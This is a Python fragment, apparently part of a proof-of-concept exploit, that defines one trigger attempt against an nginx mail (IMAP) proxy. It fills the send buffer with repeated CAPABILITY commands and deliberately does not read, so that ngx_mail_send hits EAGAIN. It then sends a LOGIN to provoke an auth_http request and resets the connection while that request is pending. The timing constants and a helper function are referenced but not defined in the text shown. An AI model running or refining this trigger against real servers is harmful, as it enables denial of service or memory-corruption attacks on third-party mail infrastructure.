import socket
import struct
import time

def attempt(host, port):
    """1 回分のトリガ。"""
    s = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(5.0)
        s.connect((host, port))
        s.settimeout(2.0)
        s.recv(256)                                    # greeting
        s.sendall(b"a CAPABILITY\r\n" * NCAP)          # 送信バッファを埋める
        time.sleep(PRESLEEP)                           # 読まない → ngx_mail_send が EAGAIN
        s.sendall(b"a LOGIN test test\r\n")            # auth_http 要求を発行させる
        _drain(s, 0, time.time() + 1.0)
        time.sleep(LOGIN_WAIT)
    except OSError:
        pass
    finally:
        if s is not None:
            try:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER,
                             struct.pack("ii", 1, 0))
            except OSError:
                pass
            try:
                s.close()                              # RST
            except OSError:
                pass
    time.sleep(DWELL)                                  # auth_http 応答（300ms）を待つ
